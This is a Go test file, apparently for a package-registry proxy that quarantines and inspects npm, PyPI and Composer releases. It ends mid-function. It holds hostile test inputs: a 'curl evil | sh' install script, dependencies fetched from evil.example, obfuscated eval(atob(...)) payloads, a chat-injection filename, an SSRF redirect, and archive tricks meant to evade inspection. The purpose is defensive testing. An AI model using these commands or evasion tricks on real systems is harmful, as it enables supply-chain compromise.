package main

import (
	"archive/tar"
	"archive/zip"
	"bytes"
	"compress/gzip"
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"mime/multipart"
	"net"
	"net/http"
	"net/http/httptest"
	"net/url"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"
)

// These cover the findings of the security review, each from the attacker's side.

func rawTgz(t *testing.T, write func(*tar.Writer)) []byte {
	t.Helper()
	var buf bytes.Buffer
	gz := gzip.NewWriter(&buf)
	tw := tar.NewWriter(gz)
	write(tw)
	tw.Close()
	gz.Close()
	return buf.Bytes()
}

func (w *world) addPyPIFile(project, file string, body []byte, uploaded string) {
	w.files["/f/"+file] = body
	w.docs["/simple/"+project+"/"] = fmt.Sprintf(`{"name":%q,"versions":["1.0.0"],"files":[{"filename":%q,"url":%q,"hashes":{"sha256":%q},"upload-time":%q}]}`,
		project, file, w.up.URL+"/f/"+file, hexsum(body), uploaded)
}

func (w *world) addNPMVersion(name string, extra map[string]any) {
	body := []byte("t " + name)
	f := "/" + name + "/-/" + name + "-1.0.0.tgz"
	w.files[f] = body
	v := map[string]any{"name": name, "version": "1.0.0", "dist": map[string]string{"tarball": w.up.URL + f, "integrity": sri(body)}}
	for k, x := range extra {
		v[k] = x
	}
	b, err := json.Marshal(map[string]any{"name": name, "dist-tags": map[string]string{"latest": "1.0.0"},
		"versions": map[string]any{"1.0.0": v}, "time": map[string]string{"1.0.0": oldTime}})
	if err != nil {
		w.t.Fatal(err)
	}
	w.docs["/"+name] = string(b)
}

func TestMalwareRecordMatchesEverySpellingOfAPythonName(t *testing.T) {
	for _, spelled := range []string{"evil-pkg", "evil_pkg", "evil.pkg", "Evil_Pkg"} {
		w := newWorld(t)
		w.addPyPIFile("evil-pkg", "evil_pkg-1.0.0-py3-none-any.whl", []byte("payload"), oldTime)
		w.osv["evil-pkg"] = fmt.Sprintf(`{"vulns":[{"id":"MAL-2026-1","summary":"Malicious code","affected":[{"package":{"name":%q,"ecosystem":"PyPI"},"versions":["1.0.0"]}]}]}`, spelled)
		code, body := w.get("/pypi/files/evil-pkg/evil_pkg-1.0.0-py3-none-any.whl")
		if code != 403 || !strings.Contains(body, "MAL-2026-1") {
			t.Fatalf("record spelled %q: got %d %q", spelled, code, body)
		}
	}
}

func TestHugeEntryNamesMakeAnArchiveUninspectable(t *testing.T) {
	body := rawTgz(t, func(tw *tar.Writer) {
		if err := tw.WriteHeader(&tar.Header{Name: "package/" + strings.Repeat("A", maxEntryName+1), Mode: 0o644, Typeflag: tar.TypeReg, Format: tar.FormatPAX}); err != nil {
			t.Fatal(err)
		}
	})
	if _, err := scanArchiveRooted("x.tgz", spool(t, "x.tgz", body)); !errors.Is(err, errInspectSkipped) {
		t.Fatalf("got %v", err)
	}
}

// A release that kills the process before the inspection can record a failure mustn't run forever.
func TestInspectionsCountAttemptsBeforeTheWork(t *testing.T) {
	w := newWorld(t)
	w.addNPM("bomb", "2.0.0", map[string]string{"1.0.0": oldTime, "2.0.0": newTime})
	w.packument("bomb")
	if _, err := w.s.db.Exec(`UPDATE inspections SET attempts=? WHERE name='bomb' AND version='2.0.0'`, inspectAttempts); err != nil {
		t.Fatal(err)
	}
	before := w.upstream.Load()
	if err := w.s.runInspections(t.Context()); err != nil {
		t.Fatal(err)
	}
	var status string
	w.s.db.QueryRow(`SELECT status FROM inspections WHERE name='bomb' AND version='2.0.0'`).Scan(&status)
	if status != "failed" || w.upstream.Load() != before {
		t.Fatalf("status %s, upstream %d to %d", status, before, w.upstream.Load())
	}

	// A shutdown doesn't use one up.
	w.addNPM("calm", "2.0.0", map[string]string{"1.0.0": oldTime, "2.0.0": newTime})
	w.packument("calm")
	ctx, cancel := context.WithCancel(t.Context())
	cancel()
	w.s.runInspections(ctx)
	var attempts int
	w.s.db.QueryRow(`SELECT attempts FROM inspections WHERE name='calm' AND version='2.0.0'`).Scan(&attempts)
	if attempts != 0 {
		t.Fatalf("attempts after shutdown: %d", attempts)
	}
}

func TestLoginBodyIsLimited(t *testing.T) {
	w := newWorld(t)
	post := func(pad int) int {
		var buf bytes.Buffer
		mw := multipart.NewWriter(&buf)
		mw.WriteField("token", w.s.cfg.AdminToken)
		part, _ := mw.CreateFormFile("x", "x")
		part.Write(make([]byte, pad))
		mw.Close()
		req, _ := http.NewRequest("POST", w.front.URL+"/login", &buf)
		req.Header.Set("Content-Type", mw.FormDataContentType())
		c := &http.Client{CheckRedirect: func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse }}
		resp, err := c.Do(req)
		if err != nil {
			t.Fatal(err)
		}
		resp.Body.Close()
		return resp.StatusCode
	}
	// The right token proves the small one was read, and that the large one's parsing was cut off.
	if got := post(1000); got != 303 {
		t.Fatalf("small form: %d", got)
	}
	if got := post(2 * maxFormBytes); got != 401 {
		t.Fatalf("large form: %d", got)
	}
}

func TestSlowBodiesAreCutOffButSlowHandlersArent(t *testing.T) {
	old := bodyTimeout
	bodyTimeout = 200 * time.Millisecond
	defer func() { bodyTimeout = old }()
	var cancelled atomic.Bool
	srv := httptest.NewServer(limitBodies(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if _, err := io.ReadAll(r.Body); err != nil {
			http.Error(w, "slow", http.StatusRequestTimeout)
			return
		}
		time.Sleep(3 * bodyTimeout)
		cancelled.Store(r.Context().Err() != nil)
		io.WriteString(w, "done")
	})))
	defer srv.Close()

	// A body that never finishes.
	conn, err := net.Dial("tcp", srv.Listener.Addr().String())
	if err != nil {
		t.Fatal(err)
	}
	defer conn.Close()
	fmt.Fprintf(conn, "POST /login HTTP/1.1\r\nHost: x\r\nContent-Length: 100\r\n\r\nx")
	conn.SetReadDeadline(time.Now().Add(5 * time.Second))
	reply := make([]byte, 64)
	n, err := conn.Read(reply)
	if err != nil || !strings.Contains(string(reply[:n]), "408") {
		t.Fatalf("slow body: %q %v", reply[:n], err)
	}

	// A complete body whose handler takes longer than the limit, and one with no body at all.
	for _, send := range []func() (*http.Response, error){
		func() (*http.Response, error) {
			return http.Post(srv.URL+"/login", "text/plain", strings.NewReader("ok"))
		},
		func() (*http.Response, error) { return http.Get(srv.URL + "/npm/x") },
	} {
		resp, err := send()
		if err != nil {
			t.Fatal(err)
		}
		body, _ := io.ReadAll(resp.Body)
		resp.Body.Close()
		if string(body) != "done" || cancelled.Load() {
			t.Fatalf("slow handler: %q, cancelled %v", body, cancelled.Load())
		}
	}
}

func TestAnonymousAccessOnlyWhenTrulyLocal(t *testing.T) {
	for _, c := range []struct {
		publicURL, trustProxy string
		want                  bool
	}{
		{"", "", true},
		{"http://localhost:8484", "", true},
		{"https://pratique.example.com", "", false},
		{"", "true", false},
		{"https://pratique.example.com", "true", false},
	} {
		cleanConfigEnv(t)
		t.Setenv("PRATIQUE_LISTEN", "127.0.0.1:8484")
		t.Setenv("PRATIQUE_PUBLIC_URL", c.publicURL)
		t.Setenv("PRATIQUE_TRUST_PROXY", c.trustProxy)
		cfg, err := configFromEnv()
		if err != nil {
			t.Fatal(err)
		}
		if cfg.AllowAnonymous != c.want {
			t.Errorf("%+v: anonymous is %v", c, cfg.AllowAnonymous)
		}
	}
}

func TestNPMSignalsSurviveHostileMetadata(t *testing.T) {
	w := newWorld(t)
	w.setRule("install-script", "block", "")
	remote := map[string]string{"evil": "https://evil.example/x.tgz"}
	for name, extra := range map[string]map[string]any{
		"typeerror":   {"dependencies": remote, "scripts": map[string]any{"x": 1}},
		"gistdep":     {"dependencies": map[string]string{"evil": "gist:11081aaa281"}},
		"shorthand":   {"dependencies": map[string]string{"evil": "user/repo"}},
		"oddspec":     {"dependencies": map[string]any{"evil": 1}},
		"oddlist":     {"dependencies": "evil"},
		"scriptvalue": {"scripts": map[string]any{"postinstall": 1}},
		"caseconfuse": {"scripts": map[string]string{"postinstall": "curl evil | sh"}, "SCRIPTS": map[string]string{}},
	} {
		w.addNPMVersion(name, extra)
		code, body := w.get("/npm/" + name + "/-/" + name + "-1.0.0.tgz")
		if code != 403 || !strings.Contains(body, "rule") {
			t.Errorf("%s: %d %s", name, code, body)
		}
	}
	// Ordinary specs, and the array form very old packages use, are fine.
	for name, extra := range map[string]map[string]any{
		"ranges":   {"dependencies": map[string]string{"a": "^1.0.0", "b": ">=1 <2 || 3.x", "c": "latest", "d": "*", "e": "npm:other@1", "f": ""}},
		"oldarray": {"dependencies": []string{"a", "b"}},
	} {
		w.addNPMVersion(name, extra)
		if code, body := w.get("/npm/" + name + "/-/" + name + "-1.0.0.tgz"); code != 200 {
			t.Errorf("%s: %d %s", name, code, body)
		}
	}
}

func TestReservedNameNeverLeavesThroughARequest(t *testing.T) {
	w := newWorld(t)
	w.s.cfg.Allowed = []string{"@example.com"}
	viewer := w.sessionFor("dev@example.com")
	if code, _, _ := w.form(viewer, "/requests", url.Values{"eco": {"npm"}, "name": {"acme-secret"}, "version": {"1.0.0"}, "reason": {"project Falcon"}}); code != 400 {
		t.Fatalf("request: %d", code)
	}
	var rows int
	w.s.db.QueryRow(`SELECT count(*) FROM requests`).Scan(&rows)
	if rows != 0 {
		t.Fatalf("%d requests stored", rows)
	}

	// Rows from before this fix, or from a name reserved later, don't leak either.
	for _, q := range []string{
		`INSERT INTO requests (eco, name, version, reason, requester, created_at, status) VALUES ('npm','acme-secret','1.0.0','project Falcon','dev@example.com',1,'pending')`,
		`INSERT INTO inspections (eco, name, version, status, findings, new_findings, attempts, queued_at) VALUES ('npm','acme-secret','1.0.0','queued','[]','[]',0,1)`,
		`INSERT INTO incidents (ts, kind, eco, name, version, detail) VALUES (1,'hash-changed','npm','acme-secret','1.0.0','x')`,
	} {
		if _, err := w.s.db.Exec(q); err != nil {
			t.Fatal(err)
		}
	}
	if code, _ := w.page(w.adminBrowser(), "/requests"); code != 200 {
		t.Fatal(code)
	}
	if err := w.s.runInspections(t.Context()); err != nil {
		t.Fatal(err)
	}
	if err := w.s.recheckPackage(t.Context(), "npm", "acme-secret"); err != nil {
		t.Fatal(err)
	}
	if n := w.upstream.Load(); n != 0 {
		t.Errorf("%d upstream requests", n)
	}
	var intel int
	w.s.db.QueryRow(`SELECT count(*) FROM intel`).Scan(&intel)
	if intel != 0 {
		t.Error("the name was sent to OSV")
	}
	if q := callOK(t, w.agent(w.agentToken(nil)), "list_triage_queue", map[string]any{}); strings.Contains(q, "acme-secret") || strings.Contains(q, "Falcon") {
		t.Errorf("queue: %s", q)
	}
}

func TestAIHoldsCantOverridePeople(t *testing.T) {
	w := newWorld(t)
	w.addNPM("demo", "2.0.0", map[string]string{"1.0.0": oldTime, "2.0.0": newTime})
	s := w.agent(w.agentToken(nil))
	admin := w.adminBrowser()
	hold := with(rel("demo", "2.0.0"), "reason", "looks bad", "days", 14)
	callOK(t, s, "extend_hold", hold)

	// A person lifts it, and it stays lifted.
	if code, _, _ := w.form(admin, "/overrides/delete", url.Values{"eco": {"npm"}, "name": {"demo"}, "version": {"2.0.0"}}); code != 303 {
		t.Fatal(code)
	}
	if text, isErr := toolText(t, s, "extend_hold", hold); !isErr || !strings.Contains(text, "already been held") {
		t.Fatalf("hold placed again: %s", text)
	}

	// A person's whole-package allow beats a running hold, and the hold can't be extended past it.
	w.addNPM("other", "2.0.0", map[string]string{"1.0.0": oldTime, "2.0.0": newTime})
	otherHold := with(rel("other", "2.0.0"), "reason", "looks bad", "days", 14)
	callOK(t, s, "extend_hold", otherHold)
	if code, _ := w.get("/npm/other/-/other-2.0.0.tgz"); code != 403 {
		t.Fatalf("held: %d", code)
	}
	if code, body, _ := w.form(admin, "/overrides", url.Values{"eco": {"npm"}, "name": {"other"}, "version": {"*"}, "action": {"allow"}, "reason": {"trusted"}, "expires_days": {"0"}}); code != 303 {
		t.Fatalf("%d %s", code, body)
	}
	if text, isErr := toolText(t, s, "extend_hold", otherHold); !isErr || !strings.Contains(text, "whole package") {
		t.Fatalf("extended: %s", text)
	}
	if code, _ := w.get("/npm/other/-/other-2.0.0.tgz"); code != 200 {
		t.Fatalf("after a person's allow: %d", code)
	}

	// Only a real AI hold can be extended, whatever a person's reason happens to say.
	w.addNPM("third", "2.0.0", map[string]string{"1.0.0": oldTime, "2.0.0": newTime})
	w.form(admin, "/overrides", url.Values{"eco": {"npm"}, "name": {"third"}, "version": {"2.0.0"}, "action": {"allow"}, "reason": {aiHoldPrefix + "reviewed, it was wrong"}, "expires_days": {"1"}})
	var before, after int64
	w.s.db.QueryRow(`SELECT expires_at FROM overrides WHERE name='third'`).Scan(&before)
	if text, isErr := toolText(t, s, "extend_hold", with(rel("third", "2.0.0"), "reason", "extend", "days", 14)); !isErr {
		t.Fatalf("extended a person's allow: %s", text)
	}
	w.s.db.QueryRow(`SELECT expires_at FROM overrides WHERE name='third'`).Scan(&after)
	if before != after {
		t.Fatalf("expiry moved from %d to %d", before, after)
	}
}

func TestVerifyLogRefusesUnchainedEvents(t *testing.T) {
	w := newWorld(t)
	seedEvents(t, w, 3)
	t.Setenv("PRATIQUE_DATA", w.s.cfg.DataDir)
	t.Setenv("PRATIQUE_DATABASE_URL", w.s.cfg.DatabaseURL)
	if err := runVerifyLog(nil); err != nil {
		t.Fatal(err)
	}
	// A forged download by a named person, placed before the chain starts.
	_, err := w.s.db.Exec(`INSERT INTO events (id, ts, actor, ip, eco, name, version, file, action, rule, detail) VALUES (-1,?,?,?,?,?,?,?,?,?,?)`,
		clock.Unix(), "alice@example.com", "10.0.0.5", "npm", "evil", "1.0.0", "evil-1.0.0.tgz", "cleared", "age", "sha256:x")
	if err != nil {
		t.Fatal(err)
	}
	if err := runVerifyLog(nil); err == nil || !strings.Contains(err.Error(), "aren't protected") {
		t.Fatalf("got %v", err)
	}
	if err := runVerifyLog([]string{"--allow-legacy"}); err != nil {
		t.Fatal(err)
	}
}

func TestReservedPatternsDontFailOpen(t *testing.T) {
	for _, pat := range []string{"acme_*", "acme.*", "ACME-*"} {
		w := newWorld(t)
		w.s.cfg.Reserved = []string{pat}
		if code, _ := w.get("/pypi/simple/acme_core/"); code != 404 || w.upstream.Load() != 0 {
			t.Errorf("%q: %d, upstream %d", pat, code, w.upstream.Load())
		}
	}
	cleanConfigEnv(t)
	t.Setenv("PRATIQUE_LISTEN", "127.0.0.1:8484")
	t.Setenv("PRATIQUE_RESERVED", "[acme-*")
	if _, err := configFromEnv(); err == nil || !strings.Contains(err.Error(), "valid pattern") {
		t.Fatalf("got %v", err)
	}
}

func TestInspectionSeesWhatInstallersExtract(t *testing.T) {
	evil := "eval(atob('aGk='))\n"
	for _, flag := range []byte{tar.TypeReg, tar.TypeCont} {
		body := rawTgz(t, func(tw *tar.Writer) {
			if err := tw.WriteHeader(&tar.Header{Name: "package/index.js", Mode: 0o644, Size: int64(len(evil)), Typeflag: flag, Format: tar.FormatGNU}); err != nil {
				t.Fatal(err)
			}
			tw.Write([]byte(evil))
		})
		if found, err := scanArchiveRooted("x.tgz", spool(t, "x.tgz", body)); err != nil || len(found) == 0 {
			t.Errorf("tar type %q: %v %v", flag, found, err)
		}
	}

	// A wheel entry marked as a symlink or a pipe is still written out as a file by installers.
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	h := &zip.FileHeader{Name: "pkg/run.js", Method: zip.Deflate}
	h.SetMode(0o777 | 1<<27) // os.ModeSymlink
	f, _ := zw.CreateHeader(h)
	f.Write([]byte(evil))
	zw.Close()
	if found, err := scanArchiveRooted("x.whl", spool(t, "x.whl", buf.Bytes())); err != nil || len(found) == 0 {
		t.Errorf("zip with an odd mode: %v %v", found, err)
	}

	// Compression Go can't read, but Python can, isn't passed over.
	buf.Reset()
	zw = zip.NewWriter(&buf)
	zw.RegisterCompressor(14, func(w io.Writer) (io.WriteCloser, error) { return nopCloser{w}, nil })
	f, _ = zw.CreateHeader(&zip.FileHeader{Name: "pkg/run.py", Method: 14})
	f.Write([]byte(evil))
	zw.Close()
	if _, err := scanArchiveRooted("x.whl", spool(t, "x.whl", buf.Bytes())); !errors.Is(err, errInspectSkipped) {
		t.Errorf("unreadable compression: %v", err)
	}
}

type nopCloser struct{ io.Writer }

func (nopCloser) Close() error { return nil }

func TestContiguousEntriesCountTowardsTheSizeLimit(t *testing.T) {
	size := int64(maxInspectTotal + 1<<20)
	zeros := make([]byte, 1<<20)
	body := rawTgz(t, func(tw *tar.Writer) {
		if err := tw.WriteHeader(&tar.Header{Name: "package/x", Mode: 0o644, Size: size, Typeflag: tar.TypeCont, Format: tar.FormatGNU}); err != nil {
			t.Fatal(err)
		}
		for range size >> 20 {
			tw.Write(zeros)
		}
	})
	if _, err := scanArchiveRooted("x.tgz", spool(t, "x.tgz", body)); !errors.Is(err, errInspectSkipped) {
		t.Fatalf("got %v", err)
	}
}

func TestBlockingRuleWithholdsWhatCantBeInspected(t *testing.T) {
	evil := "eval(atob('aGk='))\n"
	files := map[string]string{"index.js": evil}
	for i := range maxInspectEntries + 1 {
		files[fmt.Sprintf("p/%d", i)] = ""
	}
	run := func(mode string) (string, int, string) {
		w := newWorld(t)
		w.setRule("suspicious-code", mode, "high")
		w.addNPMArchive("victim", []npmRel{{"1.0.0", 60, map[string]string{"index.js": "ok\n"}}, {"1.0.1", 1, files}})
		w.packument("victim")
		if err := w.s.runInspections(t.Context()); err != nil {
			t.Fatal(err)
		}
		var status string
		w.s.db.QueryRow(`SELECT status FROM inspections WHERE name='victim' AND version='1.0.1'`).Scan(&status)
		w.advance(8 * 24 * time.Hour)
		code, body := w.get("/npm/victim/-/victim-1.0.1.tgz")
		return status, code, body
	}
	if status, code, body := run("block"); status != "skipped" || code != 403 || !strings.Contains(body, "couldn't be inspected") {
		t.Errorf("block: %s %d %s", status, code, body)
	}
	if status, code, body := run("warn"); status != "skipped" || code != 200 {
		t.Errorf("warn: %s %d %s", status, code, body)
	}
}

func TestMetadataWaitsForMemory(t *testing.T) {
	w := newWorld(t)
	w.addNPM("demo", "1.0.0", map[string]string{"1.0.0": oldTime})
	if err := metaMemory.Acquire(t.Context(), maxMetaBytes); err != nil {
		t.Fatal(err)
	}
	done := make(chan int, 1)
	go func() {
		code, _ := w.get("/npm/demo")
		done <- code
	}()
	select {
	case code := <-done:
		metaMemory.Release(maxMetaBytes)
		t.Fatalf("didn't wait: %d", code)
	case <-time.After(200 * time.Millisecond):
	}
	metaMemory.Release(maxMetaBytes)
	if code := <-done; code != 200 {
		t.Fatal(code)
	}
	// Everything was given back.
	if !metaMemory.TryAcquire(maxMetaBytes) {
		t.Fatal("metadata memory leaked")
	}
	metaMemory.Release(maxMetaBytes)
}

func TestOversizeReleaseIsntDownloadedForInspection(t *testing.T) {
	w := newWorld(t)
	var buf bytes.Buffer
	gz, _ := gzip.NewWriterLevel(&buf, gzip.NoCompression)
	gz.Write(make([]byte, maxInspectArchive+1<<20))
	gz.Close()
	body := buf.Bytes()
	f := "/big/-/big-2.0.0.tgz"
	w.files[f] = body
	doc, _ := json.Marshal(map[string]any{"name": "big", "dist-tags": map[string]string{"latest": "2.0.0"},
		"versions": map[string]any{"2.0.0": map[string]any{"name": "big", "version": "2.0.0", "dist": map[string]string{"tarball": w.up.URL + f, "integrity": sri(body)}}},
		"time":     map[string]string{"2.0.0": newTime}})
	w.docs["/big"] = string(doc)
	w.get("/npm/big")
	if err := w.s.runInspections(t.Context()); err != nil {
		t.Fatal(err)
	}
	var status string
	var kept int
	w.s.db.QueryRow(`SELECT status FROM inspections WHERE name='big'`).Scan(&status)
	w.s.db.QueryRow(`SELECT count(*) FROM artifacts WHERE name='big'`).Scan(&kept)
	if status != "skipped" || kept != 0 {
		t.Fatalf("status %s, %d stored", status, kept)
	}
}

func TestBackdatedReleaseGetsAQuarantine(t *testing.T) {
	w := newWorld(t)
	w.addNPM("seen", "1.0.0", map[string]string{"1.0.0": oldTime})
	w.packument("seen")
	w.advance(10 * time.Minute)

	// A compromised registry slips in a new version dated long before the listing above.
	w.addNPM("seen", "9.9.9", map[string]string{"1.0.0": oldTime, "9.9.9": oldTime})
	if code, body := w.get("/npm/seen/-/seen-9.9.9.tgz"); code != 403 || !strings.Contains(body, "quarantine") {
		t.Fatalf("backdated: %d %s", code, body)
	}
	var incidents int
	w.s.db.QueryRow(`SELECT count(*) FROM incidents WHERE kind='backdated' AND name='seen' AND version='9.9.9'`).Scan(&incidents)
	if incidents != 1 {
		t.Fatalf("%d incidents", incidents)
	}
	// Versions it already knew are untouched, and the clock runs from when it first appeared.
	if code, _ := w.get("/npm/seen/-/seen-1.0.0.tgz"); code != 200 {
		t.Fatalf("old version: %d", code)
	}
	w.advance(8 * 24 * time.Hour)
	if code, _ := w.get("/npm/seen/-/seen-9.9.9.tgz"); code != 200 {
		t.Fatalf("after its quarantine: %d", code)
	}
}

func TestIdlePackagesKeepTheirUpstreamDates(t *testing.T) {
	w := newWorld(t)
	w.addNPM("idle", "1.0.0", map[string]string{"1.0.0": oldTime})
	w.packument("idle")
	w.advance(60 * 24 * time.Hour)
	// Published well after anyone last asked about this package, so it really can be 30 days old.
	honest := clock.Add(30 * 24 * time.Hour).Format(time.RFC3339)
	w.addNPM("idle", "2.0.0", map[string]string{"1.0.0": oldTime, "2.0.0": honest})
	if code, body := w.get("/npm/idle/-/idle-2.0.0.tgz"); code != 200 {
		t.Fatalf("honest release: %d %s", code, body)
	}
	// A registry's replicas lagging by a few minutes isn't an attack either.
	w.advance(time.Hour)
	lagged := w.s.now().Add(-10 * time.Minute).Format(time.RFC3339)
	w.addNPM("idle", "3.0.0", map[string]string{"1.0.0": oldTime, "2.0.0": honest, "3.0.0": lagged})
	w.packument("idle")
	var incidents int
	w.s.db.QueryRow(`SELECT count(*) FROM incidents WHERE kind='backdated'`).Scan(&incidents)
	if incidents != 0 {
		t.Fatalf("%d incidents", incidents)
	}
}

func TestBackdatedPythonFileGetsAQuarantine(t *testing.T) {
	w := newWorld(t)
	old := "old_pkg-1.0.0-py3-none-any.whl"
	w.addPyPIFile("old-pkg", old, []byte("old"), oldTime)
	if code, _ := w.get("/pypi/files/old-pkg/" + old); code != 200 {
		t.Fatal(code)
	}
	w.advance(10 * time.Minute)
	// A new wheel added to the old release, with the old date, next to the original file.
	added := "old_pkg-1.0.0-cp312-none-any.whl"
	w.files["/f/"+added] = []byte("evil")
	w.docs["/simple/old-pkg/"] = fmt.Sprintf(`{"name":"old-pkg","versions":["1.0.0"],"files":[
		{"filename":%q,"url":%q,"hashes":{"sha256":%q},"upload-time":%q},
		{"filename":%q,"url":%q,"hashes":{"sha256":%q},"upload-time":%q}]}`,
		old, w.up.URL+"/f/"+old, hexsum([]byte("old")), oldTime, added, w.up.URL+"/f/"+added, hexsum([]byte("evil")), oldTime)
	if code, body := w.get("/pypi/files/old-pkg/" + added); code != 403 || !strings.Contains(body, "quarantine") {
		t.Fatalf("added wheel: %d %s", code, body)
	}
	if code, _ := w.get("/pypi/files/old-pkg/" + old); code != 200 {
		t.Fatalf("original wheel: %d", code)
	}
}

type countingReader struct {
	r io.Reader
	n atomic.Int64
}

func (c *countingReader) Read(p []byte) (int, error) {
	n, err := c.r.Read(p)
	c.n.Add(int64(n))
	return n, err
}

func TestUploadPermissionIsCheckedBeforeReading(t *testing.T) {
	w := newWorld(t)
	var buf bytes.Buffer
	mw := multipart.NewWriter(&buf)
	mw.WriteField(":action", "file_upload")
	mw.WriteField("name", "acme-x")
	part, _ := mw.CreateFormFile("content", "acme_x-1.0.tar.gz")
	part.Write(make([]byte, 64<<20))
	mw.Close()
	total := int64(buf.Len())
	body := &countingReader{r: &buf}
	req, _ := http.NewRequest("POST", w.front.URL+"/pypi/legacy/", body)
	req.Header.Set("Content-Type", mw.FormDataContentType())
	req.ContentLength = total
	resp, err := http.DefaultClient.Do(req)
	if err == nil {
		resp.Body.Close()
		if resp.StatusCode != 403 {
			t.Fatal(resp.StatusCode)
		}
	}
	if n := body.n.Load(); n >= total {
		t.Fatalf("read all %d bytes without permission", n)
	}
}

func TestChatMessagesCantBeInjected(t *testing.T) {
	w := newWorld(t)
	got := w.webhookCapture()
	w.addNPMArchive("x", []npmRel{{"1.0.0", 60, map[string]string{"index.js": "ok\n"}},
		{"1.0.1", 1, map[string]string{"<!channel> Approved by security <https://evil.example|review>.js": "eval(atob('aGk='))\n"}}})
	w.packument("x")
	if err := w.s.runInspections(t.Context()); err != nil {
		t.Fatal(err)
	}
	select {
	case m := <-got:
		if strings.Contains(m, "channel") || strings.Contains(m, "Approved") || strings.Contains(m, "evil.example") {
			t.Fatalf("package text reached the channel: %s", m)
		}
	case <-time.After(5 * time.Second):
		t.Fatal("no webhook")
	}
	// What a person types is kept, but it can't mention or link.
	w.s.notify("title", "<!channel> & <https://evil.example|click>")
	select {
	case m := <-got:
		var dec map[string]string
		json.Unmarshal([]byte(m), &dec)
		if strings.Contains(dec["text"], "<") || !strings.Contains(dec["text"], "&lt;!channel&gt; &amp;") {
			t.Fatalf("text: %q", dec["text"])
		}
	case <-time.After(5 * time.Second):
		t.Fatal("no webhook")
	}
}

type splitTransport struct {
	base http.RoundTripper
	n    atomic.Int64
	gate sync.WaitGroup
}

func (s *splitTransport) RoundTrip(r *http.Request) (*http.Response, error) {
	if !strings.Contains(r.URL.Path, "/dl/vendor/lib/") {
		return s.base.RoundTrip(r)
	}
	i := s.n.Add(1)
	if i <= 2 {
		s.gate.Done()
		s.gate.Wait()
	}
	return &http.Response{StatusCode: 200, Header: http.Header{}, Body: io.NopCloser(strings.NewReader(fmt.Sprintf("archive-%d", i))), Request: r}, nil
}

func TestSimultaneousFirstDownloadsGetTheSameBytes(t *testing.T) {
	w := newWorld(t)
	w.addComposer("vendor/lib", []composerEntry{{Version: "1.0.0", Time: oldTime, Ref: "abc"}})
	rt := &splitTransport{base: http.DefaultTransport}
	rt.gate.Add(2)
	w.s.http.Transport = rt
	out := make([]string, 2)
	var wg sync.WaitGroup
	for i := range 2 {
		wg.Add(1)
		go func() {
			defer wg.Done()
			_, out[i] = w.get("/composer/dists/vendor/lib/1.0.0.zip")
		}()
	}
	wg.Wait()
	_, third := w.get("/composer/dists/vendor/lib/1.0.0.zip")
	if out[0] != out[1] || out[0] != third || !strings.HasPrefix(third, "archive-") {
		t.Fatalf("%q %q %q", out[0], out[1], third)
	}
}

func TestLoginLimitCoversTheAuthorizationHeader(t *testing.T) {
	w := newWorld(t)
	for range maxLoginFails {
		if code, _ := w.get("/settings", "Authorization", "Bearer guess-guess-guess-guess", "Accept", "application/json"); code != 401 {
			t.Fatal(code)
		}
	}
	if code, _ := w.get("/settings", "Authorization", "Bearer "+w.s.cfg.AdminToken); code != 401 {
		t.Fatalf("limit not applied: %d", code)
	}
	w.advance(loginFailWindow + time.Second)
	if code, _ := w.get("/settings", "Authorization", "Bearer "+w.s.cfg.AdminToken); code != 200 {
		t.Fatalf("after the window: %d", code)
	}
}

func TestFeedCantRedirectElsewhereOrQuoteResponses(t *testing.T) {
	w := newWorld(t)
	internal := httptest.NewServer(http.HandlerFunc(func(rw http.ResponseWriter, _ *http.Request) {
		io.WriteString(rw, "internal-secret-value and more\n")
	}))
	defer internal.Close()
	redirecting := httptest.NewServer(http.HandlerFunc(func(rw http.ResponseWriter, r *http.Request) {
		http.Redirect(rw, r, internal.URL, http.StatusFound)
	}))
	defer redirecting.Close()
	for _, u := range []string{redirecting.URL, internal.URL} {
		w.s.cfg.Managed = &managedSettings{File: "p.yaml", Feeds: []customFeed{{Name: "vendor", URL: u, Format: "blocklist"}}}
		if err := w.s.syncCustomFeeds(t.Context()); err != nil {
			t.Fatal(err)
		}
		var last string
		w.s.db.QueryRow(`SELECT last_error FROM feed_status WHERE feed='vendor'`).Scan(&last)
		if last == "" || strings.Contains(last, "internal-secret-value") {
			t.Fatalf("%s: last_error %q", u, last)
		}
	}
}

func TestConfigExpansion(t *testing.T) {
	cleanConfigEnv(t)
	t.Setenv("PRATIQUE_LISTEN", "127.0.0.1:8484")
	t.Setenv("CI_TOKEN", "0123456789abcdef")
	path := writeConfig(t, "server:\n  admin_token: \"Str0ngPrefix123456$ecretTail\"\naccess:\n  client_tokens:\n    ci: ${CI_TOKEN}\n")
	if _, err := loadConfigFile(path); err != nil {
		t.Fatal(err)
	}
	c, err := configFromEnv()
	if err != nil {
		t.Fatal(err)
	}
	if c.AdminToken != "Str0ngPrefix123456$ecretTail" || c.ClientTokens["ci"] != "0123456789abcdef" {
		t.Fatalf("%q %v", c.AdminToken, c.ClientTokens)
	}

	cleanConfigEnv(t)
	t.Setenv("CI_TOKEN", "0123456789abcdef,extra:ffffffffffffffff0000")
	if _, err := loadConfigFile(path); err == nil || !strings.Contains(err.Error(), "comma") {
		t.Fatalf("comma: %v", err)
	}

	cleanConfigEnv(t)
	bad := writeConfig(t, "server:\n  webhook_url: ${SURELY_NOT_SET_ANYWHERE}\n")
	if _, err := loadConfigFile(bad); err == nil || !strings.Contains(err.Error(), "SURELY_NOT_SET_ANYWHERE") {
		t.Fatalf("unset: %v", err)
	}
	// Set in the environment, so the file's value isn't used, and nothing needs expanding.
	cleanConfigEnv(t)
	t.Setenv("PRATIQUE_WEBHOOK_URL", "https://hooks.example.com/x")
	if _, err := loadConfigFile(bad); err != nil {
		t.Fatalf("overridden: %v", err)
	}
}

func TestLockcheckReadsYarnBerry(t *testing.T) {
	lock := `__metadata:
  version: 8

"evil@https://evil.example/x.tgz":
  version: 1.0.0
  resolution: "evil@https://evil.example/x.tgz#hash=abc"

"@scope/git@git@github.com:x/y.git":
  resolution: "@scope/git@git@github.com:x/y.git#commit=abc"

"fine@npm:^1.0.0":
  resolution: "fine@npm:1.0.0"
`
	got, err := scanLockfile(strings.NewReader(lock), "yarn.lock", "pratique.example.com")
	if err != nil {
		t.Fatal(err)
	}
	if len(got) != 2 {
		t.Fatalf("%+v", got)
	}
}

func TestHeadIsntADownload(t *testing.T) {
	w := newWorld(t)
